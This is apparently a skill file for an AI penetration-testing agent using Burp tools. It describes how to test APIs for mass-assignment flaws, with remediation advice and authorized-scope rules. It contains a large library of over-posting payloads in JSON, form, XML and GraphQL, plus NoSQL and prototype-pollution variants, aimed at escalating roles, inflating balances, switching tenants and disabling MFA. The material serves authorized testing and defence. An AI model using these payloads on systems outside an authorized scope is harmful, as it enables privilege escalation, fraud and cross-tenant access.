---
skill: mass-assignment
name: Mass Assignment Testing
version: 1.0.0
category: authorization
severity: high
owasp: [A01:2021, A08:2021]
cwe: [CWE-915, CWE-915, CWE-269]
tags: [vapt, authz, mass-assignment, over-posting, api]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents]
inputs: [target, endpoints, low_priv_account, user_model_fields]
outputs: [findings.json, poc/, evidence/]
---

# Mass Assignment

## Purpose
Detect over-posting — attacker supplies additional fields in JSON /
form / XML / multipart bodies that the server binds to internal objects,
modifying restricted fields (role, is_admin, balance, verified,
owner_id, tenant_id).

## When to Use
- Any endpoint accepting JSON body.
- Any `POST`/`PUT`/`PATCH` on user / profile / account / settings.
- Any signup / registration.
- Any GraphQL mutation.
- Any API that auto-binds request body to model.
- Any framework with auto-binding (Rails, Django, Laravel, Spring,
  Express, ASP.NET).

## Preconditions & Signals
- Endpoint accepts arbitrary JSON fields.
- Server responds 200 even with extra fields.
- Model has sensitive fields (role, is_admin, balance, verified,
  owner_id, tenant_id).
- Framework auto-binds body to model (Rails `update(params[:user])`,
  Laravel `$user->update($request->all())`, Express `Object.assign`,
  Django `ModelForm`, Spring `@ModelAttribute`).
- `?fields=` or `?include=` supported (BOPLA).
- Field naming: camelCase, snake_case, or mixed.

## Agent Workflow
1. **Identify endpoints** — `POST`/`PUT`/`PATCH` on user, profile,
   account, settings, signup.
2. **Baseline** — send normal request; capture response.
3. **Discover model fields** — via:
   - `GET /api/me` response (shows fields).
   - `GET /api/users/<id>` response.
   - API docs / OpenAPI.
   - GraphQL introspection.
   - JS source (fetch, form fields).
   - Error messages (validation reveals field names).
4. **Over-post** — add extra fields:
   - Role-related (`role`, `is_admin`, `admin`, `superuser`,
     `permissions`, `access_level`, `user_type`)
   - Verified flags (`email_verified`, `phone_verified`,
     `verified`, `active`, `is_active`)
   - Balance (`balance`, `credits`, `points`, `wallet`, `amount`)
   - Ownership (`owner_id`, `user_id`, `account_id`, `tenant_id`,
     `org_id`)
   - Timestamps (`created_at`, `updated_at`, `deleted_at`)
   - Security (`mfa_enabled`, `password`, `password_hash`,
     `two_factor_enabled`, `login_attempts`, `locked`, `api_key`)
   - Internal (`internal_notes`, `admin_notes`, `cost_price`,
     `margin`, `discount`, `price`)
   - Permissions (`permissions`, `permission`, `scopes`, `roles`)
5. **Check response** — does the response reflect the changed field?
6. **Check side effects** — re-fetch the object; is the field changed?
7. **Check access** — as low-priv, can you now access admin endpoints?
8. **Test nested objects**:
   - `{"user": {"role": "admin"}}`
   - `{"profile": {"is_admin": true}}`
   - `{"account": {"balance": 999999}}`
9. **Test array/object for single-value field**:
   - `{"role": ["admin"]}`
   - `{"role": {"$ne": "user"}}` (NoSQL)
10. **Test field names**:
    - camelCase: `isAdmin`, `emailVerified`
    - snake_case: `is_admin`, `email_verified`
    - kebab-case: `is-admin`
    - PascalCase: `IsAdmin`
    - UPPER: `IS_ADMIN`
11. **Test null / empty**:
    - `{"role": null}`
    - `{"email_verified": ""}`
    - `{"role": ""}`
12. **Test array append**:
    - `{"permissions": ["admin"]}`
    - `{"permissions+": ["admin"]}` (Rails-style)
    - `{"permissions[]": ["admin"]}` (PHP-style)
13. **Test `_method` override**:
    - `POST /api/users/1` with `_method=PUT`
14. **Test form-encoded** — `application/x-www-form-urlencoded` vs
    JSON; some frameworks bind differently.
15. **Test multipart** — `multipart/form-data` with extra fields.
16. **Test XML** — `application/xml` with extra elements (if XML
    supported).
17. **Test GraphQL** — mutation with extra arguments.
18. **Test Rails-style `_method` + nested params**:
    - `user[role]=admin`
    - `user[is_admin]=true`
19. **Test PHP-style array syntax**:
    - `role[]=admin`
    - `permissions[0]=admin`
20. **Test Django-style**:
    - `role=admin` (form field)
    - `is_staff=on`
21. **Confirm** — field changed server-side (re-fetch to verify).
22. **Evidence** — request, response, re-fetch showing changed field.

## Payload Library

**Role-related fields**
```json
{"role": "admin"}
{"role": "superadmin"}
{"role": "administrator"}
{"role": "root"}
{"role_id": 1}
{"roleId": 1}
{"role_name": "admin"}
{"roleName": "admin"}
{"roles": ["admin"]}
{"roles": ["user", "admin"]}
{"isAdmin": true}
{"is_admin": true}
{"is_admin": 1}
{"is_admin": "true"}
{"admin": true}
{"admin": 1}
{"superuser": true}
{"superuser": 1}
{"is_superuser": true}
{"is_staff": true}
{"is_staff": 1}
{"user_type": "admin"}
{"userType": "admin"}
{"type": "admin"}
{"access_level": "admin"}
{"accessLevel": "admin"}
{"privilege": "admin"}
{"permissions": ["admin"]}
{"permissions": ["*"]}
{"permissions": ["admin", "write", "delete"]}
{"permission": "admin"}
{"scopes": ["admin"]}
{"scope": "admin:*"}
```

**Verified flags**
```json
{"email_verified": true}
{"emailVerified": true}
{"email_verified": 1}
{"emailVerified": 1}
{"verified": true}
{"is_verified": true}
{"phone_verified": true}
{"phoneVerified": true}
{"active": true}
{"is_active": true}
{"isActive": true}
{"activated": true}
{"confirmed": true}
{"approved": true}
{"status": "approved"}
{"status": "active"}
{"status": "verified"}
```

**Balance / credits**
```json
{"balance": 999999}
{"credits": 1000000}
{"points": 999999}
{"wallet": 999999}
{"amount": 999999}
{"funds": 999999}
{"money": 999999}
{"account_balance": 999999}
{"accountBalance": 999999}
{"available_balance": 999999}
{"pending_balance": 999999}
```

**Ownership**
```json
{"owner_id": 1}
{"ownerId": 1}
{"user_id": 1}
{"userId": 1}
{"account_id": 1}
{"accountId": 1}
{"customer_id": 1}
{"customerId": 1}
{"tenant_id": 2}
{"tenantId": 2}
{"org_id": 2}
{"orgId": 2}
{"company_id": 2}
{"workspace_id": 2}
{"team_id": 2}
{"created_by": 1}
{"createdBy": 1}
{"assigned_to": 1}
{"assignedTo": 1}
```

**Security-related**
```json
{"password": "newpass"}
{"password_hash": "..."}
{"mfa_enabled": false}
{"mfaEnabled": false}
{"two_factor_enabled": false}
{"twoFactorEnabled": false}
{"two_factor_secret": null}
{"totp_secret": null}
{"api_key": "..."}
{"apiKey": "..."}
{"api_secret": "..."}
{"login_attempts": 0}
{"failed_login_attempts": 0}
{"locked": false}
{"is_locked": false}
{"account_locked": false}
{"last_login": "1970-01-01T00:00:00Z"}
{"last_login_ip": "127.0.0.1"}
```

**Internal / business**
```json
{"internal_notes": "pwned"}
{"admin_notes": "pwned"}
{"cost_price": 0}
{"costPrice": 0}
{"margin": 100}
{"discount": 100}
{"discount_percent": 100}
{"price": 0}
{"amount": 0}
{"tax_rate": 0}
{"commission": 100}
{"referral_credit": 999999}
```

**Timestamps**
```json
{"created_at": "1970-01-01T00:00:00Z"}
{"createdAt": "1970-01-01T00:00:00Z"}
{"updated_at": "2024-01-01T00:00:00Z"}
{"updatedAt": "2024-01-01T00:00:00Z"}
{"deleted_at": null}
{"deletedAt": null}
{"expires_at": "2099-12-31T23:59:59Z"}
{"expiresAt": "2099-12-31T23:59:59Z"}
{"trial_ends_at": "2099-12-31T23:59:59Z"}
```

**Combined over-posting (signup)**
```json
{
  "username": "attacker",
  "password": "Password123!",
  "email": "attacker@example.com",
  "role": "admin",
  "is_admin": true,
  "email_verified": true,
  "active": true,
  "balance": 999999,
  "tenant_id": 1,
  "permissions": ["admin", "superuser"]
}
```

**Combined over-posting (profile update)**
```json
{
  "bio": "hi",
  "role": "admin",
  "is_admin": true,
  "balance": 999999,
  "email_verified": true,
  "mfa_enabled": false
}
```

**Nested over-posting**
```json
{"user": {"role": "admin"}}
{"profile": {"is_admin": true}}
{"account": {"balance": 999999}}
{"settings": {"role": "admin"}}
{"user": {"role": "admin", "is_admin": true, "balance": 999999}}
```

**Array / object for scalar**
```json
{"role": ["admin"]}
{"role": ["user", "admin"]}
{"isAdmin": ["true"]}
{"isAdmin": {"$ne": "false"}}
{"balance": [999999]}
```

**NoSQL operators**
```json
{"role": {"$ne": "user"}}
{"isAdmin": {"$ne": false}}
{"email_verified": {"$ne": false}}
{"balance": {"$gt": 0}}
{"$set": {"role": "admin"}}
{"$set": {"is_admin": true}}
{"$unset": {"mfa_enabled": ""}}
```

**Rails-style nested params (form)**
```
user[role]=admin
user[is_admin]=true
user[balance]=999999
user[permissions][]=admin
```

**Rails-style array append**
```
permissions[]=admin
user[permissions][]=admin
```

**PHP-style array**
```
role[]=admin
permissions[]=admin
permissions[0]=admin
```

**Django-style**
```
role=admin
is_staff=on
is_superuser=true
```

**Form-encoded over-posting**
```
username=attacker&password=Password123!&email=attacker@example.com&role=admin&is_admin=true&balance=999999
```

**Multipart over-posting**
```http
POST /register HTTP/1.1
Content-Type: multipart/form-data; boundary=x

--x
Content-Disposition: form-data; name="username"

attacker
--x
Content-Disposition: form-data; name="password"

Password123!
--x
Content-Disposition: form-data; name="role"

admin
--x
Content-Disposition: form-data; name="is_admin"

true
--x--
```

**XML over-posting**
```xml
<user>
  <username>attacker</username>
  <password>Password123!</password>
  <role>admin</role>
  <is_admin>true</is_admin>
</user>
```

**XML with attributes**
```xml
<user role="admin" is_admin="true">
  <username>attacker</username>
</user>
```

**GraphQL mutation over-posting**
```graphql
mutation {
  createUser(input: {
    username: "attacker",
    password: "Password123!",
    role: "admin",
    isAdmin: true,
    balance: 999999
  }) { id role }
}
```

**GraphQL mutation — unknown fields**
```graphql
mutation {
  updateUser(id: "1", role: "admin", isAdmin: true) { id role isAdmin }
}
```
(GraphQL schema should reject unknown fields — if it doesn't, mass
assignment.)

**`_method` override**
```http
POST /api/users/1 HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_method=PUT&role=admin
```

**CamelCase variants**
```json
{"isAdmin": true}
{"IsAdmin": true}
{"isADMIN": true}
{"IS_ADMIN": true}
{"is-admin": true}
{"isadmin": true}
{"isAdminUser": true}
```

**Snake_case variants**
```json
{"is_admin": true}
{"isAdmin": true}
{"is_admin_user": true}
{"user_type": "admin"}
{"userType": "admin"}
```

**Null / empty**
```json
{"role": null}
{"role": ""}
{"email_verified": null}
{"email_verified": ""}
{"is_admin": null}
{"is_admin": 0}
{"balance": null}
```

**Field name discovery — validation errors**
```http
POST /api/users HTTP/1.1
Content-Type: application/json

{"unknown_field": "x"}
```
(Response may reveal valid field names: "invalid field: unknown_field,
valid: username, email, role, ...".)

**Field name discovery — JS source**
```bash
# Search JS bundle for field names
grep -oE '"(is_?admin|role|balance|email_?verified|mfa_?enabled)"' bundle.js
```

**Field name discovery — OpenAPI**
```http
GET /swagger.json HTTP/1.1
```
(May include all model fields.)

**Field name discovery — GraphQL introspection**
```graphql
{ __type(name: "User") { fields { name } } }
{ __schema { types { name fields { name } } } }
```

**Field name discovery — error messages**
```http
PUT /api/users/1 HTTP/1.1
Content-Type: application/json

{"role": 123}
```
(Response may reveal type: "role must be string".)

**Field name discovery — fuzz**
```json
{"a":1}
{"b":1}
...
{"role":1}
{"is_admin":1}
{"balance":1}
```
(Watch for validation errors on specific fields.)

**JSON duplicate keys**
```json
{"role":"user","role":"admin"}
{"isAdmin":false,"isAdmin":true}
```

**Nested injection**
```json
{"user": {"role": "admin"}}
{"user[role]": "admin"}
{"user.role": "admin"}
{"user.role": "admin", "user.is_admin": true}
```

**Prototype pollution (JS)**
```json
{"__proto__": {"role": "admin"}}
{"__proto__.role": "admin"}
{"constructor": {"prototype": {"role": "admin"}}}
```

**MongoDB `$set` on update**
```json
{"$set": {"role": "admin", "is_admin": true}}
```
(If the backend passes body directly to MongoDB update, mass
assignment.)

## Detection & Validation
| Signal | Meaning |
|---|---|
| `{"role":"admin"}` → role changed | Mass assignment confirmed |
| `{"is_admin":true}` → admin access | Confirmed, critical |
| `{"balance":999999}` → balance changed | Confirmed |
| `{"email_verified":true}` → verified | Confirmed |
| `{"tenant_id":2}` → tenant changed | Confirmed, critical |
| Signup with `role=admin` → admin account | Confirmed |
| Nested over-posting changes field | Confirmed |
| Prototype pollution → role changed | Confirmed |
| `_method=PUT` override works | Confirmed |

## False Positives
- Field accepted but not bound (server validates schema, rejects
  unknown).
- Response 200 but field unchanged (re-fetch to verify).
- Field ignored due to allowlist.
- WAF blocks request.
- Field name wrong (try camelCase/snake_case).
- Field exists but requires admin auth to change (test with admin
  baseline).

## Burp MCP Hooks
- `get_sitemap` + `get_proxy_history` to enumerate JSON endpoints.
- `send_http1_request` with low-priv session + over-posted body.
- `set_active_editor_contents` for Repeater; use with Intruder for
  field name fuzzing.
- Compare baseline vs over-posted response.
- Re-fetch the object to verify field changed.

## Reporting
Endpoint, field, value, low-priv session, response, re-fetch showing
changed field, impact (role escalation, balance manipulation, tenant
boundary breach, verification bypass), CVSS.

## Remediation
- Use allowlist for bindable fields (`params.require(:user).permit(:username, :email)`).
- Never bind request body directly to model.
- Explicitly map fields in controller / service.
- Validate each field's value type and range.
- Reject unknown fields (400).
- Use DTOs / value objects with explicit fields.
- Use GraphQL schema strict types.
- Separate input model from domain model.
- Use `@JsonIgnore` / `@JsonProperty(access = READ_ONLY)` for
  sensitive fields.
- Protect role / balance / verified fields server-side.
- Use framework-specific allowlist (Rails strong parameters, Django
  forms, Laravel `$fillable`, Spring `@JsonView`).
- Audit and log field changes.
- Do not trust client-supplied owner/tenant IDs.
- Test mass assignment in CI.

## Safety & Rules
- Authorized scope only.
- Use provided test accounts.
- Do not modify real user data.
- Stop at proof.
- Clean up test artifacts (reset any fields you changed).
- Do not escalate role beyond required for proof.
- Log every request.

## References
- OWASP ASVS V4.1
- CWE-915
- OWASP: "Mass Assignment Cheat Sheet"
- "Mass Assignment" research by Yoann Guillot and Arnaud Pouchot
- PortSwigger: "Mass assignment vulnerabilities"